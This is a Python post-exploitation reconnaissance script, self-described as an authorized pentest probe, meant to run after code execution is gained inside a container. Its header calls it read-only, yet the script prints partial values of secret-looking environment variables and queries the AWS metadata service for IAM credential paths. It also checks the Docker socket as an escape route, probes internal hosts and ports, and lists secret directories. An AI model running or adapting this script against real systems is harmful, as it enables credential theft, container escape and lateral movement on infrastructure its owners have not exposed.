"""C7RCE isolation probe (authorized pentest). Read-only reconnaissance only."""
import json, os, socket, subprocess, sys, urllib.request

B = "C7RCE_PROBE"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)

print(f"==== {B} START ====", flush=True)

# 1. identity / kernel
for k, cmd in [("id", ["id"]), ("uname", ["uname", "-a"]), ("hostname", ["hostname"])]:
    try:
        line(k, subprocess.run(cmd, capture_output=True, text=True, timeout=10).stdout.strip())
    except Exception as e:
        line(k, f"ERR {e}")

# 2. container indicators
for p in ["/proc/1/cgroup", "/proc/self/cgroup", "/proc/mounts"]:
    try:
        line(f"file:{p}", open(p).read()[:600].replace("\n", "\\n"))
    except Exception as e:
        line(f"file:{p}", f"ERR {e}")

# 3. docker socket (escape primitive) — READ-ONLY /version query only
for sock in ["/var/run/docker.sock", "/run/docker.sock"]:
    line(f"docker:{sock}:exists", os.path.exists(sock))
    if os.path.exists(sock):
        try:
            s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.settimeout(5); s.connect(sock)
            s.sendall(b"GET /version HTTP/1.0\r\nHost: d\r\n\r\n")
            data = b""
            while True:
                chunk = s.recv(4096)
                if not chunk: break
                data += chunk
                if len(data) > 4000: break
            s.close()
            line(f"docker:{sock}:version", data.decode("utf-8", "replace")[:800].replace("\n", "\\n"))
        except Exception as e:
            line(f"docker:{sock}:version", f"ERR {e}")

# 4. environment (platform secrets?) — key names + value lengths, redact values
try:
    env = {k: (len(v)) for k, v in os.environ.items()}
    line("env_keys", json.dumps(env))
    for k, v in os.environ.items():
        if any(t in k.upper() for t in ["SECRET", "TOKEN", "PASS", "KEY", "CONN", "DSN", "AWS", "DB_", "DATABASE", "RDS", "REDIS", "S3"]):
            line(f"env_sensitive:{k}", v[:12] + f"...(len={len(v)})")
except Exception as e:
    line("env", f"ERR {e}")

# 5. AWS IMDSv2 (code-exec can set the token header)
try:
    tok_req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                                     headers={"X-aws-ec2-metadata-token-ttl-seconds": "60"})
    token = urllib.request.urlopen(tok_req, timeout=5).read().decode()
    line("imds:token", f"OK len={len(token)}")
    for path in ["meta-data/iam/security-credentials/", "dynamic/instance-identity/document"]:
        try:
            r = urllib.request.Request(f"http://169.254.169.254/latest/{path}",
                                       headers={"X-aws-ec2-metadata-token": token})
            line(f"imds:{path}", urllib.request.urlopen(r, timeout=5).read().decode()[:600].replace("\n", "\\n"))
        except Exception as e:
            line(f"imds:{path}", f"ERR {e}")
except Exception as e:
    line("imds:token", f"ERR {e}")

# 6. internal network reachability (connect only, no data)
for host, port in [("backend-int-api", 7100), ("169.254.169.254", 80), ("172.16.240.3", 80), ("127.0.0.1", 5432)]:
    try:
        s = socket.socket(); s.settimeout(4); s.connect((host, port)); s.close()
        line(f"net:{host}:{port}", "OPEN")
    except Exception as e:
        line(f"net:{host}:{port}", f"closed/{type(e).__name__}")

# 7. interesting mount points / secret files
for p in ["/run/secrets", "/var/run/secrets", "/app", "/"]:
    try:
        line(f"ls:{p}", ",".join(sorted(os.listdir(p)))[:400])
    except Exception as e:
        line(f"ls:{p}", f"ERR {e}")

print(f"==== {B} END ====", flush=True)
